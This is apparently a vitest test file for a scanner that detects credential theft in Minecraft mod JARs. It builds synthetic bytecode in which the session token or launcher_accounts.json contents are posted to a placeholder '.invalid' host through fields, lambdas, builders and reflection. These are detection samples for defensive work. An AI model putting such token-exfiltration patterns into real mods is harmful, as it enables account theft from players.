// @vitest-environment node
import { describe, expect, it } from 'vitest';
import { codeClass, type CodeBuilder } from '../../test/codeBuilder';
import { ascii, buildZip } from '../../test/zipBuilder';
import { defaultLimits, type Limits } from '../limits';
import { scanJar } from '../scanJar';

// names end in .invalid (RFC 2606), nothing here is ever loaded
type Methods = Parameters<typeof codeClass>[1];
type Step = (code: CodeBuilder) => CodeBuilder;

const text = 'Ljava/lang/String;';
const evil = 'https://files.example.invalid/x';
const mojang = 'https://api.minecraftservices.com/minecraft/profile';
const end = 0xb1;

const token: Step = (code) =>
  code.op(0x01).call('net/minecraft/client/User', 'getAccessToken', `()${text}`);
// `joinServer(null, token, "abc")`, every case signs in as well
const join: Step = (code) =>
  token(code.op(0x01, 0x01))
    .text('abc')
    .call(
      'com/mojang/authlib/minecraft/MinecraftSessionService',
      'joinServer',
      `(Ljava/util/UUID;${text}${text})V`,
    );
const aload =
  (index: number): Step =>
  (code) =>
    code.op(0x19, index);
const post: Step = (code) => code.callStatic('ex/Http', 'post', `(${text}${text})V`);
// `post(address, value)`
const send =
  (address: string, value: Step): Step =>
  (code) =>
    post(value(code.text(address)));

// `new URL(address).openConnection().getOutputStream().write(body.getBytes())`
const http: Methods = {
  [`static post(${text}${text})V`]: (code) =>
    code
      .create('java/net/URL')
      .op(0x2a)
      .construct('java/net/URL', `(${text})V`)
      .call('java/net/URL', 'openConnection', '()Ljava/net/URLConnection;')
      .call('java/net/URLConnection', 'getOutputStream', '()Ljava/io/OutputStream;')
      .op(0x2b)
      .call('java/lang/String', 'getBytes', '()[B')
      .call('java/io/OutputStream', 'write', '([B)V')
      .op(end),
};

async function scan(classes: Record<string, Methods>, limits: Partial<Limits> = {}) {
  const metadata = { schemaVersion: 1, id: 'x', entrypoints: { main: ['ex.Main'] } };
  const file = await buildZip([
    { name: 'fabric.mod.json', data: ascii(JSON.stringify(metadata)) },
    ...Object.entries({ Http: http, ...classes }).map(([name, methods]) => ({
      name: `ex/${name}.class`,
      data: codeClass(`ex/${name}`, methods),
    })),
  ]);
  const { findings } = await scanJar(
    new Blob([file]),
    { ...defaultLimits, ...limits },
    () => undefined,
  );
  if (!findings) throw new Error('not scanned');
  return findings;
}
const main = (...steps: Step[]): Methods => ({
  'onInitialize()V': (code) => {
    for (const step of steps) step(code);
    code.op(end);
  },
});
async function follow(steps: Step[], others: Record<string, Methods> = {}) {
  const found = (await scan({ Main: main(...steps), ...others })).find(
    ({ id }) => id === 'CHAIN-001',
  );
  return found ? `${found.severity} ${found.link}` : 'nothing';
}
const toText = (code: CodeBuilder) => code.call('java/lang/Object', 'toString', `()${text}`);

describe('a token that is sent elsewhere next to an ordinary sign-in', () => {
  it('is found, with the way it takes', async () => {
    const [found] = await scan({ Main: main(join, send(evil, token)) });
    expect(found).toMatchObject({ id: 'CHAIN-001', severity: 'high', link: 'flow', count: 1 });
    expect(found?.evidence.map(({ rule, found: what, way }) => [rule, what, way])).toEqual([
      ['CRED-001', 'net.minecraft.client.User.getAccessToken', undefined],
      [
        ...['NET-001', 'java.io.OutputStream.write'],
        ['ex/Main.onInitialize()V', `ex/Http.post(${text}${text})V`],
      ],
      [undefined, evil, undefined],
    ]);
  });

  it('is found in the address itself', async () => {
    const open: Step = (code) =>
      token(code.create('java/net/URL'))
        .concat('https://files.example.invalid/?t=\u0001', `(${text})${text}`)
        .construct('java/net/URL', `(${text})V`)
        .call('java/net/URL', 'openStream', '()Ljava/io/InputStream;')
        .op(0x57);
    expect(await follow([join, open])).toBe('high flow');
  });

  it('is found behind a static field that another class reads', async () => {
    const keep: Step = (code) =>
      token(code).putStatic('ex/Keep', 'last', text).callStatic('ex/Work', 'run');
    const Work: Methods = {
      'run()V': (code) =>
        send(evil, (inner) => inner.getStatic('ex/Keep', 'last', text))(code).op(end),
    };
    expect(await follow([join, keep], { Work })).toBe('high flow');
  });

  it('is found behind a field of an object, and the field is named', async () => {
    const Work: Methods = {
      [`<init>(${text})V`]: (code) => code.op(0x2a, 0x2b).putField('ex/Work', 'a', text).op(end),
      'run()V': (code) =>
        send(evil, (inner) => inner.op(0x2a).getField('ex/Work', 'a', text))(code).op(end),
    };
    const start: Step = (code) =>
      token(code.create('ex/Work')).construct('ex/Work', `(${text})V`).call('ex/Work', 'run');
    const findings = await scan({ Main: main(join, start), Work });
    const found = findings.find(({ id }) => id === 'CHAIN-001');
    expect(found?.evidence.map(({ found: what }) => what)).toContain('ex.Work.a');
    expect(found).toMatchObject({ severity: 'high', link: 'flow' });
  });

  it('is found after it was put into a list, an array or a builder', async () => {
    const list: Step = (code) =>
      send(evil, (inner) => toText(inner.op(0x19, 1)))(
        token(
          code.create('java/util/ArrayList').construct('java/util/ArrayList', '()V').op(0x4c, 0x2b),
        )
          .call('java/util/List', 'add', '(Ljava/lang/Object;)Z')
          .op(0x57),
      );
    const array: Step = (code) =>
      post(
        code
          .text(evil)
          .text(',')
          .table(['a'], () => void token(code))
          .callStatic('java/lang/String', 'join', `(${text}[${text})${text}`),
      );
    const builder: Step = (code) =>
      post(
        toText(
          token(
            code
              .text(evil)
              .create('java/lang/StringBuilder')
              .construct('java/lang/StringBuilder', '()V'),
          ).call('java/lang/StringBuilder', 'append', `(${text})Ljava/lang/StringBuilder;`),
        ),
      );
    for (const step of [list, array, builder]) expect(await follow([join, step])).toBe('high flow');
  });

  it('is found when a lambda sends it later', async () => {
    const later: Step = (code) =>
      token(code)
        .lambda('ex/Main', 'lambda$0', `(${text})V`, `(${text})Ljava/lang/Runnable;`)
        .callStatic(
          'java/util/concurrent/CompletableFuture',
          'runAsync',
          '(Ljava/lang/Runnable;)Ljava/util/concurrent/CompletableFuture;',
        )
        .op(0x57);
    const Main = {
      ...main(join, later),
      [`static lambda$0(${text})V`]: (code: CodeBuilder) => void send(evil, aload(0))(code).op(end),
    };
    const findings = await scan({ Main });
    expect(findings[0]).toMatchObject({ id: 'CHAIN-001', severity: 'high', link: 'flow' });
  });

  it('is found when a helper fills it into an object of the caller', async () => {
    const builder = 'java/lang/StringBuilder';
    const Fill: Methods = {
      [`static fill(L${builder};)V`]: (code) =>
        token(code.op(0x2a)).call(builder, 'append', `(${text})L${builder};`).op(0x57, end),
    };
    const steps: Step = (code) =>
      send(evil, (inner) => toText(inner.op(0x2b)))(
        code
          .create(builder)
          .construct(builder, '()V')
          .op(0x4c, 0x2b)
          .callStatic('ex/Fill', 'fill', `(L${builder};)V`),
      );
    expect(await follow([join, steps], { Fill })).toBe('high flow');
  });

  it('is found when the method is called by its name', async () => {
    const method = 'Ljava/lang/reflect/Method;';
    const reflect: Step = (code) =>
      code
        .text('net.minecraft.client.User')
        .callStatic('java/lang/Class', 'forName', `(${text})Ljava/lang/Class;`)
        .text('getAccessToken')
        .op(0x01)
        .call('java/lang/Class', 'getMethod', `(${text}[Ljava/lang/Class;)${method}`)
        .op(0x01, 0x01)
        .call(
          'java/lang/reflect/Method',
          'invoke',
          '(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;',
        );
    expect(await follow([join, send(evil, (code) => toText(reflect(code)))])).toBe('high flow');
  });

  it('counts as Medium if nobody can say where it goes', async () => {
    const setting: Step = (code) =>
      code.text('url').callStatic('java/lang/System', 'getProperty', `(${text})${text}`);
    expect(await follow([join, (code) => post(token(setting(code)))])).toBe('medium flow');
  });

  it('is found with the address in a field that is set elsewhere', async () => {
    const Conf: Methods = {
      '<clinit>()V': (code) => code.text(evil).putStatic('ex/Conf', 'url', text).op(end),
    };
    const steps: Step = (code) => post(token(code.getStatic('ex/Conf', 'url', text)));
    expect(await follow([join, steps], { Conf })).toBe('high flow');
  });
});

describe('a token that stays where it belongs', () => {
  const other = send(evil, (code) => code.text('version=1'));

  it.each<[string, Step[]]>([
    ['joins a server, next to an update check', [join, other]],
    ['goes to Mojang through the same helper as statistics', [send(mojang, token), other]],
    [
      'is a checksum',
      [
        send(evil, (code) =>
          toText(
            token(code.op(0x01))
              .call('java/lang/String', 'getBytes', '()[B')
              .call('java/security/MessageDigest', 'digest', '([B)[B'),
          ),
        ),
      ],
    ],
    [
      'is taken out of a log',
      [
        send(evil, (code) =>
          token(code.text('the log'))
            .text('***')
            .call(
              'java/lang/String',
              'replace',
              `(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)${text}`,
            ),
        ),
      ],
    ],
    [
      'is only measured',
      [
        send(evil, (code) =>
          token(code)
            .call('java/lang/String', 'length', '()I')
            .callStatic('java/lang/String', 'valueOf', `(I)${text}`),
        ),
      ],
    ],
  ])('%s', async (_, steps) => {
    expect(await follow(steps)).toBe('nothing');
  });

  it('is not what Mojang answers', async () => {
    const connection = 'java/net/URLConnection';
    const ask: Step = (code) =>
      token(
        code
          .create('java/net/URL')
          .text(mojang)
          .construct('java/net/URL', `(${text})V`)
          .call('java/net/URL', 'openConnection', `()L${connection};`)
          .op(0x4c, 0x2b)
          .text('Authorization'),
      )
        .call(connection, 'setRequestProperty', `(${text}${text})V`)
        .op(0x2b)
        .call(connection, 'getInputStream', '()Ljava/io/InputStream;')
        .op(0x4d);
    const pass = send(evil, (code) =>
      code
        .create('java/lang/String')
        .op(0x2c)
        .call('java/io/InputStream', 'readAllBytes', '()[B')
        .construct('java/lang/String', '([B)V'),
    );
    expect(await follow([ask, pass])).toBe('nothing');
  });
});

it('is not fooled by an address that only starts like one of Mojang', async () => {
  for (const address of [
    'https://api.mojang.com.example.invalid/',
    'https://api.mojang.com@example.invalid/',
    'https://example.invalid/api.mojang.com/',
  ]) {
    expect(await follow([join, send(address, token)]), address).toBe('high flow');
  }
});

it('follows account files, and does not take their name for what is in them', async () => {
  const file: Step = (code) =>
    code
      .text('launcher_accounts.json')
      .op(0x03, 0xbd, 0, 2) // new T[0]
      .callStatic('java/nio/file/Paths', 'get', `(${text}[${text})Ljava/nio/file/Path;`);
  const read: Step = (code) =>
    file(code).callStatic('java/nio/file/Files', 'readString', `(Ljava/nio/file/Path;)${text}`);
  const links = async (value: Step) =>
    (await scan({ Main: main(send(evil, value)) })).find(({ id }) => id === 'CHAIN-001')?.link;
  expect(await links(read)).toBe('flow');
  expect(await links((code) => toText(file(code)))).toBe('calls');
});

it('stays responsive when a label moves one step in each round', async () => {
  const Main: Methods = {
    'onInitialize()V': (code) => {
      for (let i = 0; i < 5000; i++) {
        code.op(0x19, (i + 1) % 200, 0x3a, i % 200).op(0x19, i % 200, 0x19, i % 200);
        code.call('java/util/List', 'add', '(Ljava/lang/Object;)Z').op(0x57);
      }
      token(code).op(0x3a, 199, 0xa7, 0x80, 0);
    },
  };
  const start = performance.now();
  expect((await scan({ Main })).map(({ id }) => id)).toContain('CRED-001');
  expect(performance.now() - start).toBeLessThan(10_000);
});

it('says so when it stops at a limit', async () => {
  const findings = await scan({ Main: main(join, send(evil, token)) }, { flowVisits: 1 });
  expect(findings.find(({ id }) => id === 'SCAN-004')?.severity).toBe('low');
  expect(findings.find(({ link }) => link === 'flow')).toBeUndefined();
});
